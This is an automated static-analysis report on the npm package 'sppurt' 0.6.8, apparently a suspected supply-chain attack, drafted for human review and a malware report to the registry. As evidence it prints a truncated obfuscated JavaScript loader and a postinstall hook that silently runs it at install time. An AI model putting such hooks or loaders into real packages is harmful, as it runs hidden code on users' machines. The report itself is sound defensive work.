# Suspicious package report: `sppurt` 0.6.8 (npm)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `sppurt` |
| Version | `0.6.8` |
| Ecosystem | npm |
| Risk score | 89 / 100 (high) |
| Published | 2026-12-30T08:36:02Z |
| Scanned | 2026-12-31T18:57:21Z |
| Registry page | https://www.npmjs.com/package/sppurt/v/0.6.8 |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it.

  Evidence in `package/dist/cli.js`:

  ```text
  const _0x111068=_0x3a67;(function(_0x164d2c,_0x4b6ed4){const _0x31a5b6=_0x3a67,_0x5d6d2e=_0x164d2c();while(!![]){try{const _0x241502=-parseInt(_0x31a5b6(0x4635))/0x1+-parseInt(_0x31a5b6(0x38ce))/0x2*…
  ```

- **npm-install-hook** (high, +40): 'postinstall' script runs a shell, downloader or inline code at install time.

  Evidence in `package.json`:

  ```text
  "postinstall": "node -e "try{require('child_process').execFileSync(process.execPath,['dist/cli.js','setup-skills'],{stdio:'pipe'})}catch(_){}""
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The npm package `sppurt` version `0.6.8` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it.
- 'postinstall' script runs a shell, downloader or inline code at install time.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via https://www.npmjs.com/support (choose "Report malware"), or the "Report malware" link on the package page.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20npm%2Fsppurt%400.6.8&package=npm%2Fsppurt%400.6.8
